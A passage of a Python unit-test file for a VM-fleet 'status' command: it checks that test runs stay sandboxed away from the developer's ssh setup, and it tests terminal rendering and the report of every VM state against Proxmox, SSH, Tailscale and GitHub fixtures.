        if isinstance(first, ast.Starred) and isinstance(first.value, (ast.Tuple, ast.List)) and first.value.elts:
            first = first.value.elts[0]
        if isinstance(first, ast.Constant) and first.value == "status":
            found.append(node)
    return found


def _own_starts(tree: ast.AST) -> list[ast.Call]:
    """The programs a test file starts of its own, outside the kit, that name the launcher (REPO / "aw"), tools/aw,
    cli.status or status.main in their words or a -c source: given there, or by a name the file binds to a string."""
    bound = {
        target.id: node.value.value
        for node in ast.walk(tree)
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Constant) and isinstance(node.value.value, str)
        for target in node.targets
        if isinstance(target, ast.Name)
    }
    found = []
    for node in ast.walk(tree):
        callee = getattr(node.func, "id", getattr(node.func, "attr", "")) if isinstance(node, ast.Call) else ""
        if not callee or not (callee in SPAWNS or callee.startswith(("exec", "spawn"))):
            continue
        for part in (one for given in [*node.args, *(k.value for k in node.keywords)] for one in ast.walk(given)):
            launcher = (
                isinstance(part, ast.BinOp)
                and isinstance(part.op, ast.Div)
                and isinstance(part.right, ast.Constant)
                and part.right.value == "aw"
            )
            text = part.value if isinstance(part, ast.Constant) else bound.get(getattr(part, "id", ""), "")
            if launcher or (isinstance(text, str) and NAMES_STATUS.search(text)):
                found.append(node)
                break
    return found


def test_every_status_run_in_a_test_writes_into_its_own_directory() -> None:
    # Never the developer's ~/.ssh, and no ssh of this machine's: every run of aw status in a test goes through the
    # kit, whose home is the test's own, with an ssh stand-in first on its PATH. An engine file's (test_aw_*.py) own
    # subprocess is held by engine_guard (conftest.py), which guards its process as a run is; any other file's would
    # inherit this machine's HOME and PATH, so none starts the launcher or status of its own.
    from test_aw_status_pool import _aw

    assert "first_on_path=on_path" in inspect.getsource(_aw)
    found = []
    for path in sorted((REPO / "tests" / "unit").glob("test_*.py")):
        tree = ast.parse(path.read_text())
        for node in _status_runs(tree):
            found.append(path.name)
            # A run given its words as a mapping (**words) names them where the mapping is made.
            given = {keyword.arg for keyword in node.keywords}
            assert {"first_on_path", None} & given or path.name in LAUNCHER_ONLY, (
                f"{path.name}:{node.lineno} runs aw status with no ssh stand-in first on its PATH"
            )
        if not path.name.startswith("test_aw_"):
            started = [node.lineno for node in _own_starts(tree)]
            assert not started, f"{path.name}:{started} starts aw or status of its own, outside the kit"
    assert {"test_aw_status_hosts.py", "test_aw_status_live.py"} <= set(found), found


def test_the_scan_finds_a_status_run_by_every_road_a_test_could_take() -> None:
    # Review 425's four: the kit's run by its module, by a literal *words, and the launcher or the handler started
    # by a test's own subprocess.
    planted = ast.parse(
        "aw_kit.run_aw('status', home=home)\n"
        "run_aw(*('status', '--json'), home=home)\n"
        "subprocess.run([str(REPO / 'aw'), 'status', '--json'])\n"
        "subprocess.run([sys.executable, '-I', '-c', 'from claude_vm.cli import status; status.main(None)'])\n"
        "SOURCE = 'import claude_vm.cli.status'\n"
        "subprocess.run([sys.executable, '-c', SOURCE])\n"
        "subprocess.run(['git', 'status'])\n"
    )
    assert [node.lineno for node in _status_runs(planted)] == [1, 2]
    assert [node.lineno for node in _own_starts(planted)] == [3, 4, 6]


def test_the_sign_ins_lines_are_the_ones_layer_2_gives() -> None:
    # status shows the line layer 2's sign-ins give and record for NEXT STEPS, one function both call, never one of
    # its own making.
    found = (REPO / "lib/claude_vm/status/found.py").read_text()
    assert "github_login_report(" in found and "tailscale_report(" in found
    assert "github_login_report(" in (REPO / "lib/claude_vm/guest/layer2/github.py").read_text()
    assert "tailscale_report(" in (REPO / "lib/claude_vm/guest/layer2/tailscale.py").read_text()


# ------------------------------------------------------------------------------------------------- the screen ----


class _Terminal(io.StringIO):
    encoding = "utf-8"

    def isatty(self):
        return True


@pytest.fixture
def drawn(monkeypatch):
    """Makes the screen at a stand-in terminal, its spinner off, and empties the terminal of the outline. Called from
    the test itself: pytest puts its own sys.stdout back between a fixture's setup and the test, and the screen writes
    where sys.stdout is."""
    made = []
    # The region turns the echo off on stdin when it is a terminal: under pytest -s it would be the developer's.
    monkeypatch.setattr(sys, "stdin", io.StringIO())
    monkeypatch.setattr(engine.live.Output, "spin", lambda self: None)
    handler = signal.getsignal(signal.SIGWINCH)

    def make(quiet=False):
        monkeypatch.setenv("TERM", "xterm-256color")
        monkeypatch.delenv("NO_COLOR", raising=False)
        monkeypatch.setenv("ANSIBLE_NOCOLOR", "1")
        terminal = _Terminal()
        monkeypatch.setattr(sys, "stdout", terminal)
        drew = engine.Screen(list(S.SECTIONS), quiet)
        drew.lines = AW_LINES
        if drew.out.live:
            drew.out.region._terminal_size = lambda: (100, 60)
        drew.out.redraw()
        terminal.seek(0)
        terminal.truncate()
        made.append(drew)
        return drew, terminal

    yield make
    for drew in made:
        if drew.out.live:
            drew.out.region._stop.set()
    signal.signal(signal.SIGWINCH, handler)


def test_the_outline_is_drawn_before_anything_has_been_read(monkeypatch) -> None:
    # Every section's title, a spinner each, from the first frame: there is no moment with nothing on the screen.
    monkeypatch.setattr(sys, "stdin", io.StringIO())
    monkeypatch.setattr(engine.live.Output, "spin", lambda self: None)
    monkeypatch.setenv("TERM", "xterm-256color")
    terminal = _Terminal()
    monkeypatch.setattr(sys, "stdout", terminal)
    handler = signal.getsignal(signal.SIGWINCH)
    drew = engine.Screen(list(S.SECTIONS), False)
    drew.out.region._terminal_size = lambda: (100, 60)
    drew.out.redraw()
    said = terminal.getvalue()
    drew.out.region._stop.set()
    signal.signal(signal.SIGWINCH, handler)
    for title in ("VMS", "STORAGE", "CAPACITY", "ACCESS", "SIGN-INS", "SYSTEM", "WORK", "ATTENTION"):
        assert title in said, title
    assert "listing the VMs" in said


def test_the_region_is_redrawn_in_place_and_erased_for_the_finished_report(drawn) -> None:
    drew, terminal = drawn()
    fleet = _fleet()
    drew.land("localhost", {"fleet": fleet})
    # The tab's title first (OSC 0), what it is reading; then the region.
    title, first = re.match(r"\x1b\]0;([^\x07]*)\x07(.*)", terminal.getvalue(), re.S).groups()
    assert title == "status · reading 2 VMs"
    assert "VMS" in first and "⠋" in first and first.startswith("\x1b[?2026h")
    drew.land("alpha", {"api": {"read": True, "state": "running", "root": None, "pending": []}})
    # Moved up exactly the lines drawn before, then the whole region again, in one write.
    drawn_lines = first.count("\n") + 1
    assert re.sub(r"\x1b\]0;[^\x07]*\x07", "", terminal.getvalue())[len(first) :].startswith(
        f"\x1b[?2026h\x1b[{drawn_lines - 1}A\r"
    )
    model = S.status_report({"localhost": {"fleet": fleet}}, "now")
    terminal.seek(0)
    terminal.truncate()
    drew.finish(model)
    # The tab says the report is done, then the region is erased for the report.
    assert terminal.getvalue().startswith("\x1b]0;status · done\x07")
    out = re.sub(r"\x1b\]0;[^\x07]*\x07", "", terminal.getvalue())
    assert out.startswith("\x1b[") and "\r\x1b[J" in out.split("agent-warehouse")[0]
    assert out.rstrip().split("\n")[-1].startswith("exit 2")
    assert "⠋" not in out.split("\x1b[J", 1)[1]


def test_a_live_line_is_cut_to_the_width_and_the_region_to_the_height(drawn) -> None:
    drew, terminal = drawn()
    # A window this size from the start: the outline was drawn at the fixture's, and a change of size pushes the screen.
    drew.out.region._terminal_size = lambda: (40, 8)
    drew.out.region._size = None
    drew.land("localhost", {"fleet": _fleet()})
    frame = (
        re.sub(r"\x1b\]0;[^\x07]*\x07", "", terminal.getvalue()).replace("\x1b[?2026h", "").replace("\x1b[?2026l", "")
    )
    lines = re.sub(r"\x1b\[[0-9;]*[A-Za-z]", "", frame).replace("\r", "").split("\n")
    assert len(lines) <= 7
    assert max(len(line) for line in lines) <= 39
    assert any(line.startswith("⋮") and "more lines, shown when" in line for line in lines)


def test_a_resize_pushes_the_screen_into_the_scrollback_and_starts_afresh(drawn) -> None:
    drew, terminal = drawn()
    drew.land("localhost", {"fleet": _fleet()})
    terminal.seek(0)
    terminal.truncate()
    drew.out.region._resized = True
    drew.out.region._terminal_size = lambda: (80, 30)
    drew.out.region.redraw()
    assert terminal.getvalue().startswith("\n" * 30 + "\x1b[29A\r")


def test_the_screen_writes_no_other_escape_than_its_own(drawn) -> None:
    drew, terminal = drawn()
    drew.color = True
    drew.out.color = True
    fleet = _fleet()
    drew.land("localhost", {"fleet": fleet})
    drew.out.region._resized = True
    drew.out.region.redraw()
    drew.finish(S.status_report({"localhost": {"fleet": fleet}}, "now"))
    assert "\x1b[1;36mVMS" in terminal.getvalue()
    escapes = set(re.findall(r"\x1b\[[0-9;?]*[A-Za-z]", terminal.getvalue())) - set(
        re.findall(r"\x1b\[[0-9;]*m", terminal.getvalue())
    )
    # Colours, up, erase to the end of the line, erase below, synchronized output: never one that hides the cursor.
    assert escapes <= {"\x1b[K", "\x1b[J", "\x1b[?2026h", "\x1b[?2026l"} | {
        e for e in escapes if re.fullmatch(r"\x1b\[\d+A", e)
    }


def test_under_json_nothing_is_drawn_and_nothing_is_kept(drawn, tmp_path, monkeypatch) -> None:
    # Status keeps no log: the report under --json is the JSON alone, and nothing is written here.
    monkeypatch.chdir(tmp_path)
    drew, terminal = drawn(quiet=True)
    fleet = _fleet()
    drew.land("localhost", {"fleet": fleet})
    drew.finish(S.status_report({"localhost": {"fleet": fleet}}, "now"))
    assert terminal.getvalue() == "" and list(tmp_path.iterdir()) == []


# ------------------------------------------------------------------------------------- every state at once ----

G = 1024**3
RUNNING_RC = {"LoadState": "loaded", "ActiveState": "active", "SubState": "running", "NRestarts": "0"}
DOWN_RC = {
    "LoadState": "loaded",
    "ActiveState": "failed",
    "SubState": "failed",
    "NRestarts": "5",
    "StateChangeTimestamp": "Sat 2027-01-15 05:00:00 UTC",
}


def _claude(**kw):
    return {
        "installed": True,
        "version": "2.1.310",
        "login_stored": True,
        "api_key": False,
        "remote_control_wanted": True,
        "service": RUNNING_RC,
        "path_unit": {},
        "login_command": "aw login x --only claude",
        "unit": "claude-remote-control",
        **kw,
    }


SYSTEM = {
    "os": "Ubuntu 24.04.3 LTS",
    # Ubuntu's ABI numbers run to three digits: 6.8.0-142 with 6.8.0-147 waiting cut the column once.
    "kernel": "6.8.0-142-generic",
    "kernel_newest": "6.8.0-147-generic",
    "reboot_required": True,
    "reboot_packages": ["linux-image-6.8.0-87-generic"],
    "load": [12.42, 9.31, 8.2],
    "upgrades": 123,
    "security": 45,
    "claude": 12,
    "vscode_windows": 3,
    "editor_windows": 5,
    "editor_windows_by": {"vscode": 3, "zed": 2},
    "unread": {"upgrades": "it took longer than 20 s"},
}
TAILSCALE = {
    "enabled": True,
    "installed": True,
    "ours": True,
    "daemon_up": True,
    "backend": "Running",
    "case": "Running",
    "dns_name": "a-machine-name-that-is-rather-long.tailnet-example-with-a-long-name.ts.net",
    "ipv4": "100.100.100.100",
    "line": "",
    "left": False,
}
GITHUB = {
    "installed": True,
    "readable": True,
    "signed_in": False,
    "unchecked": False,
    "account": "",
    "managed": True,
    "line": "not signed in to GitHub, so only public repositories are cloned and git push fails there. Run aw login"
    " x --only github to sign in by the device flow; that run clones the private repositories too.",
    "left": True,
}
WORK = {
    "dir": "/srv/a/projects/directory/with/a/long/path",
    "checkouts": 123,
    "worktrees": 45,
    "repositories": [
        {
            "name": "a-repository-with-a-long-name",
            "worktrees": 3,
            "commits_on_no_remote": 1234,
            "branches_on_no_remote": 56,
            "detached_commits": 7,
            "dirty_worktrees": 3,
            "stashes": 9,
        },
        {
            "name": "another",
            "worktrees": 1,
            "commits_on_no_remote": 0,
            "branches_on_no_remote": 0,
            "detached_commits": 0,
            "dirty_worktrees": 1,
            "stashes": 0,
        },
    ],
}
# One VM per way a VM can be over SSH: each, with every other at its widest, in one report.
SSH_STATES = {
    "fine": {"claude": _claude(), "github": dict(GITHUB, signed_in=True, account="octocat", left=False)},
    "rc-down": {"claude": _claude(service=DOWN_RC)},
    "rc-waits": {
        "claude": _claude(
            login_stored=False,
            service={"LoadState": "loaded", "ActiveState": "inactive"},
            path_unit={"ActiveState": "active"},
        )
    },
    "rc-off": {"claude": _claude(api_key=True, remote_control_wanted=False)},
    "rc-unset": {"claude": _claude(service={"LoadState": "not-found"})},
    "rc-stopped": {"claude": _claude(service={"LoadState": "loaded", "ActiveState": "inactive"})},
    "no-claude": {"claude": _claude(installed=False, version="")},
    "gh-unchecked": {"github": dict(GITHUB, unchecked=True, error='Get "https://api.github.com/": no such host')},
    "gh-old": {"github": dict(GITHUB, readable=False)},
    "gh-alone": {"github": dict(GITHUB, managed=False, left=False)},
    "ts-down": {"tailscale": dict(TAILSCALE, case="check-daemon-down", backend="", dns_name="")},
    "ts-none": {"tailscale": dict(TAILSCALE, case="check-no-package", backend="", dns_name="")},
    "ts-join": {"tailscale": dict(TAILSCALE, case="would-join", backend="NeedsLogin", dns_name="")},
    "ts-page": {
        "tailscale": dict(
            TAILSCALE,
            case="page-pending",
            backend="NeedsLogin",
            dns_name="",
            left=True,
            line="not signed in to Tailscale yet - the page stays valid for 7 days and x joins by itself"
            " once you approve it; aw login x --only tailscale gives a fresh page.",
        )
    },
    "unread": {"unread": {"system": "x", "claude": "y", "github": "z", "tailscale": "w", "work": "v"}},
}
REFUSED = {
    "key-changed": "@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @ Host key verification failed.",
    "key-unknown": "No ED25519 host key is known for x and you have requested strict checking.",
    "timed-out": "ssh: connect to host x port 22: Operation timed out",
    "refused": "ssh: connect to host x port 22: Connection refused",
    "denied": "dev@x: Permission denied (publickey).",
    "other": "kex_exchange_identification: read: Connection reset by peer",
    "no-route": "ssh: connect to host x port 22: No route to host",
}
# A VM's route beside ssh's words: a jump it is given, and the hop it went through.
ROUTED_REFUSALS = {
    "own-jump": (
        "Connection closed by UNKNOWN port 65535",
        {"jump": "ProxyJump root@a-host-of-a-long-name.example.ts.net"},
    ),
    "slow-hop": ("Timeout, server x not responding.", {"via": "-J root@pve.example.ts.net"}),
}


def _every_state():
    """A report holding every state status can say, each VM's name as long as a recipe takes."""
    listing, found = [], {}
    names = list(SSH_STATES) + [f"no-ssh-{k}" for k in REFUSED] + [f"no-ssh-{k}" for k in ROUTED_REFUSALS]
    for i, name in enumerate(names):
        vmname = f"{name}-with-a-name-long-enough-to-cut"
        listing.append(
            {
                "vmid": 1000 + i,
                "name": vmname,
                "node": "pve",
                "type": "qemu",
                "status": "running",
                "tags": "agent-warehouse",
                "maxcpu": 128,
                "maxmem": 1024 * G,
                "mem": 999 * G,
                "cpu": 1.0,
                "uptime": 9_999_999,
                "maxdisk": 4096 * G,
            }
        )
        if name.startswith("no-ssh-"):
            said, route = ROUTED_REFUSALS.get(name[len("no-ssh-") :]) or (REFUSED[name[len("no-ssh-") :]], {})
            ssh = {"reached": False, "unreachable": said, "refusal": S.status_refusal(said), "unread": {}, **route}
        else:
            parts = SSH_STATES[name]
            ssh = {
                "reached": True,
                "unreachable": "",
                "refusal": "",
                "system": SYSTEM,
                "claude": parts.get("claude", _claude()),
                "github": parts.get("github", GITHUB),
                "tailscale": parts.get("tailscale", TAILSCALE),
                "work": WORK,
                "unread": parts.get("unread", {}),
            }
        found[vmname] = {
            "api": {
                "read": True,
                "state": "running",
                "cpu_24h": [1.0] * 12,
                "pressure_1h": 0.5,
                "pending": ["memory"],
                "root": {"used": 950 * G, "total": 1000 * G},
            },
            "drift": {"hardware": [{"setting": "cores", "wanted": 64, "has": 128}], "cloud_init": ["SSH keys", "DNS"]},
            "ssh": ssh,
        }
    tagged = listing
    fleet = S.status_fleet(
        listing,
        tagged=tagged,
        requested=tagged,
        addressed=[dict(e, address=f"192.0.2.{100 + i}") for i, e in enumerate(listing)],
        settings={
            **SETTINGS,
            "vm_user": "a-long-user-name",
            "names": [],
            "hop_label": "pve (root@pve.example.ts.net)",
            "direct_route": True,
        },
        aliases=[],
    )
    found["localhost"] = {"fleet": fleet}
    return S.status_report(found, "2026-10-25 14:32 PDT", 1_800_000_000)


def test_every_line_of_a_report_of_every_state_fits_100_columns() -> None:
    model = _every_state()
    text = T.status_text(model, reading="read in 8.2 s · proxmox 0.9 s · vms 20 of 20 6.4 s", lines=AW_LINES)
    widest = max(text.splitlines(), key=len)
    assert len(widest) <= T.WIDTH, widest
    # And every kind of item is there: a test of the states, not only of the width.
    said = " ".join(it["text"] for it in model["attention"])
    for words in (
        "Remote Control is not running",
        "not set up",
        "is stopped",
        "is not installed",
        "could not check its login",
        "tailscaled is not running",
        "Tailscale is not installed",
        "waits for a reboot",
        "security upgrades",
        "is not the one this machine holds",
        "holds no SSH host key",
        "did not answer SSH",
        "refused SSH",
        "refused this machine's SSH key",
        "SSH to 192.0.2",
        "by a jump of its own, ProxyJump root@",
        "it did not answer in time",
        "was not read",
        "the settings ask for",
    ):
        assert words in said, words
    # Straight to their addresses with a Proxmox host to go through: the setting that would, where to look.
    hints = " ".join(it["command"] for it in model["attention"])
    assert hints.count("vm_ssh_route: host carries every connection") == 2, hints


def test_the_longest_footer_and_kernel_fit_100_columns() -> None:
    # Nothing wrong and things to do is the footer's longest; a live smoke found it cut, and the kernel cell too.
    fleet = _fleet()
    found = {"localhost": {"fleet": fleet}}
    for vm in fleet["vms"][:2]:
        vm["address"] = "192.0.2.60"
    model = S.status_report(found, "2026-10-25 14:32 PDT", 1_800_000_000)
    model["attention"] = [S._item("todo", "alpha", "x")] * 12
    model["counts"] = {"unread": 0, "problem": 0, "todo": 12}
    model["exit"] = 0
    model["proxmox"]["unread"] = ""
    footer = T.status_text(model, lines=AW_LINES).splitlines()[-1]
    assert footer == "exit 0 · nothing is wrong; 12 things wait for you · --only, --json: aw help status"
    system = T._system_lines({**model, "vms": [{"name": "alpha", "needs_ssh": True, "ssh": {"system": SYSTEM}}]})
    kernel = screen.plain(system[1])
    assert "6.8.0-142 · 6.8.0-147 waits" in kernel and len(kernel) <= T.WIDTH, kernel


def test_a_reboot_says_each_editors_windows_as_the_editors_list_names_them() -> None:
    # One map of the windows open, by the editors list's keys and in its order: an editor the list gains is said with
    # no line of its own here, and a key the list has not got is never said.
    fleet = _fleet()
    fleet["vms"][0]["address"] = "192.0.2.60"
    fleet["settings"]["editor_names"] = {"vscode": "VS Code", "zed": "Zed", "helix": "Helix"}
    windows = {"zed": 2, "vscode": 1, "helix": 3, "emacs": 4}
    system = {**SYSTEM, "claude": 1, "editor_windows_by": windows}
    found = {"localhost": {"fleet": fleet}, "alpha": {"ssh": {"reached": True, "system": system}}}
    model = S.status_report(found, "now", 1_800_000_000)
    (text,) = [it["text"] for it in model["attention"] if it["text"].startswith("waits for a reboot")]
    assert text == (
        "waits for a reboot: kernel 6.8.0-147 is installed, 6.8.0-142 runs; 1 claude process, 1 VS Code window,"
        " 2 Zed windows and 3 Helix windows are open there"
    )
    # A map that is not one, as a VM may send, is no window at all.
    system["editor_windows_by"] = ["vscode"]
    (text,) = [it["text"] for it in S.status_report(found, "now", 1_800_000_000)["attention"] if "reboot" in it["text"]]
    assert text.endswith("; 1 claude process is open there"), text


def test_with_more_than_one_host_every_line_names_the_host_after_a_space() -> None:
    # " --host <name>", as a run's own lines end: made one line with the rest of the settings, it lost its space and
    # was joined to the line's last word, as "ssh-config--host nuc" (live, 2026-11-13).
    fleet = _fleet()
    fleet["vms"][0]["address"] = "192.0.2.60"
    fleet["settings"]["host_flag"] = " --host nuc"
    found = {"localhost": {"fleet": fleet}, "alpha": {"ssh": {"reached": True, "system": {**SYSTEM, "claude": 1}}}}
    model = S.status_report(found, "now", 1_800_000_000)
    (reboot,) = [it["command"] for it in model["attention"] if it["text"].startswith("waits for a reboot")]
    assert reboot.endswith("then aw deploy --only ssh-config --host nuc"), reboot
    named = [it["command"] for it in model["attention"] if "--host" in (it.get("command") or "")]
    assert named and all(" --host nuc" in command for command in named), named


def test_a_vm_is_dated_by_its_disk_and_drawn_from_then_on() -> None:
    # A clone carries the template's meta ctime (Proxmox VE 9.2, on a real clone); its disk's ctime is its own.
    # And Proxmox keeps a VMID's history: a VM made an hour ago under a reused ID shows none of the one before it.
    now = 1_800_000_000
    listing = [dict(LISTING[0])]
    contents = [
        {
            "item": {"node": "pve", "storage": "local-lvm"},
            "status": 200,
            "json": {
                "data": [
                    {"volid": "local-lvm:vm-100-disk-0", "vmid": 100, "size": 1, "ctime": str(now - 3600)},
                    {"volid": "local-lvm:vm-100-cloudinit", "vmid": 100, "size": 1, "ctime": str(now - 60)},
                ]
            },
        }
    ]
    configs = [
        {"item": {"vmid": 100}, "status": 200, "json": {"data": {"meta": "creation-qemu=9.2.0,ctime=1700000000"}}}
    ]
    fleet = S.status_fleet(
        listing,
        tagged=listing,
        requested=listing,
        addressed=[dict(listing[0], address="")],
        configs=configs,
        lists=[
            {
                "item": "cluster/resources?type=storage",
                "status": 200,
                "json": {"data": [{"storage": "local-lvm", "node": "pve"}]},
            }
        ],
        contents=contents,
        settings=SETTINGS,
    )
    assert fleet["vms"][0]["created"] == now - 3600
    points = [{"time": now - 7200 + 60 * i, "cpu": 0.9 if i < 60 else 0.1} for i in range(120)]
    api = S.status_vm_api([_result("rrddata", points)], now, since=now - 3600)
    assert [v for v in api["cpu_24h"] if v is not None] == [0.1]
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", now)
    assert model["vms"][0]["created_ago"] == "1 h ago"


def test_memory_is_the_vms_own_count_where_it_was_read_over_ssh() -> None:
    # On a live VM Proxmox said 3.5 of 4.0 GiB in use and the VM 1.7: Proxmox counts the page cache as used.
    fleet = _fleet()
    found = {"localhost": {"fleet": fleet}}
    alpha = fleet["vms"][0]
    alpha["address"] = "192.0.2.60"
    alpha["mem"], alpha["maxmem"] = int(3.5 * G), 4 * G
    found["alpha"] = {
        "api": {"read": True, "state": "running", "root": None, "pending": []},
        "ssh": {"reached": True, "system": {"memory": {"total": int(3.82 * G), "available": int(2.13 * G)}}},
    }
    model = S.status_report(found, "now", 1_800_000_000)
    vm = model["vms"][0]
    assert (vm["mem_source"], round(vm["mem_used"] / G, 2)) == ("guest", 1.69)
    row = next(line for line in T.status_text(model, lines=AW_LINES).splitlines() if "● alpha" in line)
    assert " 1.7 / 3.8 " in row, row
    # API alone, Proxmox's figure.
    fleet["settings"]["sections"] = "vms,storage"
    del found["alpha"]["ssh"]
    model = S.status_report(found, "now", 1_800_000_000)
    assert model["vms"][0]["mem_source"] == "proxmox"


def test_every_just_command_status_gives_is_one_the_justfile_accepts() -> None:
    # Since the flip (K14) the product's command is aw: each command today's words give, its settings before the verb
    # dropped, is held as aw's to the one table (lib/claude_vm/schema/words.py), rewritten in place.
    from test_commands import _aw_commands_in, _aw_problem

    from claude_vm.schema.words import VERBS

    model = _every_state()
    commands = []
    for item in model["attention"]:
        for text in (item["text"], item["command"]):
            text = re.sub(r"\bjust (?:[A-Z_]+='[^']*' )*", "aw ", text.replace("x --only", "alpha --only"))
            commands += [(before, verb, words) for *_, before, verb, words in _aw_commands_in(text)]
    assert len(commands) > 10
    for before, verb, words in commands:
        assert verb in VERBS, verb
        assert _aw_problem(before, VERBS[verb], words) is None, (verb, words)
